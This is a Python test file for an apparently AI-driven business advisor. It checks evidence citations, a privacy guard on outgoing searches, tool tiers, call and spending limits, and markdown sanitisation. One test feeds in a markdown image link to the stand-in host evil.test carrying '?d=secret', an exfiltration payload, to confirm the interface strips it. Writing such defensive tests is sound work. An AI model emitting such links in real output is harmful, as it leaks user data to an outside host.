"""Offline tests for evidence IDs and the control layer."""

import unittest
from types import SimpleNamespace

from box3_advisor import control, evidence
from box3_advisor.business import BusinessProfile
from box3_advisor.library import Passage
from box3_advisor.research import Signal

PROFILE = BusinessProfile(
    name="Armatech Associates",
    industry="Industrial inspection services",
    what_it_does="Ultrasonic testing of pipelines for midstream operators in Texas.",
    structure="Forty technicians in four field crews, one engineering lead.",
    management_model="Founder-led, with crew chiefs scheduling their own jobs.",
    objectives="Win the Permian pipeline integrity contract renewal next spring.",
    current_problem="Report turnaround takes eleven days and clients complain.",
)


class Evidence(unittest.TestCase):
    def test_ids_by_source_and_no_duplicates(self):
        reg = evidence.EvidenceRegistry()
        web = Signal("web", "Article", "snippet", "https://a.test")
        self.assertEqual(reg.add_signal(web), "W1")
        self.assertEqual(reg.add_signal(web), "W1")
        self.assertEqual(reg.add_signal(Signal("arxiv", "Paper", "abs", "https://arxiv.org/x")), "A1")
        self.assertEqual(reg.add_signal(Signal("sec_edgar", "10-K", "s", "https://sec.gov/f")), "S1")
        self.assertEqual(reg.add_signal(Signal("openalex", "Trend", "counts", "https://openalex.org")), "O1")
        self.assertEqual(reg.add_supplied("deck.pdf", "text"), "U1")
        summary = Passage("summary:x#1", "summary", "Weak signals", "CIPHER", "book", None, "text")
        course = Passage("course:a.pdf#p3-1", "course", "Article", "Page 3", "a.pdf", 3, "value text")
        self.assertEqual(reg.add_passage(summary), "L1")
        self.assertEqual(reg.add_passage(course), "C1")
        self.assertEqual(reg.get("C1").page, 3)
        self.assertEqual(len(reg), 7)

    def test_opened_document_upgrades_the_snippet(self):
        reg = evidence.EvidenceRegistry()
        reg.add_signal(Signal("web", "Article", "short", "https://a.test"))
        same = reg.add_signal(Signal("document", "Article", "a much longer excerpt of the page", "https://a.test"))
        self.assertEqual(same, "W1")
        self.assertIn("much longer", reg.get("W1").excerpt)

    def test_unknown_citations_are_found(self):
        reg = evidence.EvidenceRegistry()
        reg.add_signal(Signal("web", "A", "s", "https://a.test"))
        self.assertEqual(reg.unknown_citations(["Backed by W1 and W7.", "See C2, and W7 again."]), ["W7", "C2"])
        self.assertEqual(evidence.cited_ids("W1, A2 and W1"), ["W1", "A2"])
        # Ordinary words and numbers aren't mistaken for citations.
        self.assertEqual(reg.unknown_citations(["A 10-K from Q3 2025 at 5W power"]), [])

    def test_round_trip_keeps_ids_and_numbering(self):
        reg = evidence.EvidenceRegistry()
        reg.add_signal(Signal("web", "A", "s", "https://a.test"))
        restored = evidence.EvidenceRegistry.from_dict(reg.to_dict())
        self.assertEqual(restored.add_signal(Signal("web", "A", "s", "https://a.test")), "W1")
        self.assertEqual(restored.add_signal(Signal("web", "B", "s", "https://b.test")), "W2")

    def test_prompt_lists_the_excerpts(self):
        reg = evidence.EvidenceRegistry()
        reg.add_signal(Signal("web", "Drone report", "Drones cut inspection time", "https://a.test", "2026-01-02"))
        text = reg.to_prompt()
        self.assertIn("[W1] Drone report (web, 2026-01-02)", text)
        self.assertIn("Drones cut inspection time", text)
        self.assertEqual(evidence.EvidenceRegistry().to_prompt(), "(No evidence gathered yet.)")


class Privacy(unittest.TestCase):
    def test_name_and_private_phrases_are_blocked(self):
        guard = control.PrivacyGuard(PROFILE, "drone pipeline inspection")
        self.assertIn("name", guard.check("Armatech Associates drones"))
        self.assertIn("private detail", guard.check("report turnaround takes eleven days industry"))
        self.assertIn("private detail", guard.check("Permian pipeline integrity contract renewal"))

    def test_general_industry_searches_are_fine(self):
        guard = control.PrivacyGuard(PROFILE, "drone pipeline inspection")
        for query in ("drone pipeline inspection adoption", "ultrasonic testing market growth",
                      "midstream operators inspection technology", "industrial inspection services AI"):
            with self.subTest(query):
                self.assertIsNone(guard.check(query))

    def test_what_the_user_put_in_the_subject_is_allowed(self):
        guard = control.PrivacyGuard(PROFILE, "Armatech Associates report turnaround takes eleven days")
        self.assertIsNone(guard.check("Armatech Associates report turnaround takes eleven days"))

    def test_no_business_blocks_nothing(self):
        self.assertIsNone(control.PrivacyGuard().check("anything at all here"))


class Controls(unittest.TestCase):
    def test_every_tool_has_a_tier(self):
        self.assertEqual(control.TOOL_TIERS["propose_business_profile"], "confirm")
        self.assertEqual(control.TOOL_TIERS["watch_subject"], "confirm")
        self.assertEqual(control.TOOL_TIERS["classify"], "record")
        self.assertEqual(control.TOOL_TIERS["search_library"], "read")
        self.assertEqual(set(control.TOOL_TIERS.values()), {"read", "record", "confirm"})

    def test_fixed_rules(self):
        state = control.RunState()
        self.assertIn("Classify", control.check_rules("write_deep_dive", state))
        state.run_id, state.box = "r1", 1
        self.assertIn("Score the value", control.check_rules("write_deep_dive", state))
        state.has_value_score = True
        self.assertIsNone(control.check_rules("write_deep_dive", state))
        self.assertIn("only for Box 3", control.check_rules("build_roadmap", state))
        state.box = 3
        self.assertIn("system review first", control.check_rules("build_roadmap", state))
        state.has_review = True
        self.assertIsNone(control.check_rules("build_roadmap", state))
        self.assertIsNone(control.check_rules("research", control.RunState()))

    def test_same_failing_call_is_refused_after_two_failures(self):
        c = control.Controller()
        call = {"question": "q"}
        for _ in range(2):
            self.assertIsNone(c.before("research", call))
            c.record("research", call, "Failed", ok=False)
        self.assertIn("failed twice", c.before("research", call))
        self.assertIsNone(c.before("research", {"question": "different"}))

    def test_tool_call_limit(self):
        c = control.Controller(control.Limits(max_tool_calls=2))
        self.assertIsNone(c.before("search_library", {"query": "a"}))
        self.assertIsNone(c.before("search_library", {"query": "b"}))
        self.assertIn("2 tool calls", c.before("search_library", {"query": "c"}))
        self.assertTrue(c.out_of_budget)

    def test_spending_cap_weights_token_types(self):
        c = control.Controller(control.Limits(token_budget=10_000))
        c.budget.add(SimpleNamespace(input_tokens=1000, output_tokens=1000,
                                     cache_creation_input_tokens=0, cache_read_input_tokens=10_000))
        self.assertEqual(c.budget.weighted, 1000 + 5000 + 1000)
        self.assertFalse(c.out_of_budget)
        c.budget.add(SimpleNamespace(input_tokens=3000, output_tokens=0))
        self.assertTrue(c.out_of_budget)
        self.assertEqual(c.stop_reason(), "the spending cap for one message")
        self.assertIn("spending cap", c.before("search_library", {"query": "x"}))

    def test_unknown_tool_and_activity_log(self):
        c = control.Controller()
        self.assertIn("no tool", c.before("delete_everything", {}))
        c.record("research", {"question": "drone adoption"}, "8 findings", why="Need adoption evidence")
        entry = c.log_as_dicts()[0]
        self.assertEqual((entry["tool"], entry["tier"], entry["target"]), ("research", "record", "drone adoption"))
        self.assertEqual(entry["why"], "Need adoption evidence")


class SecurityReviewFixes(unittest.TestCase):
    def guard(self, name):
        profile = PROFILE.model_copy(update={"name": name})
        return control.PrivacyGuard(profile, "")

    def test_name_variants_are_caught(self):
        g = self.guard("Acme Corp, Inc.")
        for query in ("acme-corp layoffs", "AcmeCorp layoffs", "Acme  Corp layoffs", "acme inc pricing", "acme pricing"):
            with self.subTest(query):
                self.assertIsNotNone(g.check(query))
        self.assertIsNone(g.check("academic acmes research"))  # Words, not letters inside words
        self.assertIsNotNone(self.guard("Armatech Associates").check("armatech drones"))
        self.assertIsNone(self.guard("Armatech Associates").check("armature repair"))

    def test_markdown_images_are_neutralized(self):
        from box3_advisor import ui

        text = ui.md("Costs $5 ![x](https://evil.test/?d=secret)\n[ref]: https://evil.test/img.png")
        self.assertNotIn("![", text)
        self.assertIn("\\$5", text)
        self.assertIn("\\[ref]:", text)


if __name__ == "__main__":
    unittest.main()
